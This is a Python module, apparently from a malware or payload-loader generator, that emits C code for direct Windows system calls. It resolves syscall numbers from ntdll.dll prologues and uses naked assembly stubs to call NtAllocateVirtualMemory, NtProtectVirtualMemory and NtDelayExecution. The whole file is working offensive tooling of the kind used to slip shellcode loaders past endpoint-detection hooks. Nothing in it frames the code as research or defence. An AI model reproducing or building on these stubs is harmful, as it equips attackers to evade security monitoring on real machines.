from __future__ import annotations

from src.common.logger import get_m3_logger

_log = get_m3_logger()

def generate_syscall_stub() -> str:
    return r"""
#include <winternl.h>

static DWORD get_ssn(const char* func_name) {
    HMODULE h_ntdll = GetModuleHandleA("ntdll.dll");
    if (!h_ntdll) return 0;

    BYTE* p_func = (BYTE*)GetProcAddress(h_ntdll, func_name);
    if (!p_func) return 0;

    if (p_func[0] == 0x4C && p_func[1] == 0x8B && p_func[2] == 0xD1 && p_func[3] == 0xB8) {
        return *(DWORD*)(p_func + 4);
    }
    return 0;
}

__attribute__((naked)) DWORD syscall_stub_6args(DWORD ssn, DWORD64 a1, DWORD64 a2, DWORD64 a3, DWORD64 a4, DWORD64 a5, DWORD64 a6) {
    __asm__ __volatile__ (
        "mov %rdx, %r10\n\t"       // a1 -> R10
        "mov %r8, %rdx\n\t"        // a2 -> RDX
        "mov %r9, %r8\n\t"         // a3 -> R8
        "mov 0x28(%rsp), %r9\n\t"  // a4 (RegionSize) -> R9
        "mov 0x30(%rsp), %rax\n\t" // load a5
        "mov %rax, 0x28(%rsp)\n\t" // shift a5 to 5th arg position
        "mov 0x38(%rsp), %rax\n\t" // load a6
        "mov %rax, 0x30(%rsp)\n\t" // shift a6 to 6th arg position
        "mov %ecx, %eax\n\t"       // ssn -> EAX
        "syscall\n\t"
        "ret\n\t"
    );
}

NTSTATUS sys_NtAllocateVirtualMemory(
    HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits,
    PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect
) {
    static DWORD ssn = 0;
    if (!ssn) {
        ssn = get_ssn("NtAllocateVirtualMemory");
        if (!ssn) return -1;
    }
    
    return syscall_stub_6args(
        ssn, (DWORD64)ProcessHandle, (DWORD64)BaseAddress,
        (DWORD64)ZeroBits, (DWORD64)RegionSize, (DWORD64)AllocationType, (DWORD64)Protect
    );
}

NTSTATUS sys_NtProtectVirtualMemory(
    HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize,
    ULONG NewProtect, PULONG OldProtect
) {
    static DWORD ssn = 0;
    if (!ssn) {
        ssn = get_ssn("NtProtectVirtualMemory");
        if (!ssn) return -1;
    }

    return syscall_stub_6args(
        ssn, (DWORD64)ProcessHandle, (DWORD64)BaseAddress,
        (DWORD64)RegionSize, (DWORD64)NewProtect, (DWORD64)OldProtect, 0
    );
}
"""

def generate_delay_syscall_stub() -> str:
    return r"""
// Syscall stub cho NtDelayExecution
__attribute__((naked)) DWORD syscall_stub_2args(DWORD ssn, DWORD64 a1, DWORD64 a2) {
    __asm__ __volatile__ (
        "mov %rdx, %r10\n\t"      // arg1 -> r10 (Alertable)
        "mov %r8, %rdx\n\t"       // arg2 -> rdx (DelayInterval)
        "mov %ecx, %eax\n\t"      // ssn -> eax
        "syscall\n\t"
        "ret\n\t"
    );
}

NTSTATUS sys_NtDelayExecution(BOOLEAN Alertable, PLARGE_INTEGER DelayInterval) {
    static DWORD ssn = 0;
    if (!ssn) {
        ssn = get_ssn("NtDelayExecution");
        if (!ssn) return -1;
    }
    return syscall_stub_2args(ssn, (DWORD64)Alertable, (DWORD64)DelayInterval);
}
"""

__all__ = [
    "generate_syscall_stub",
]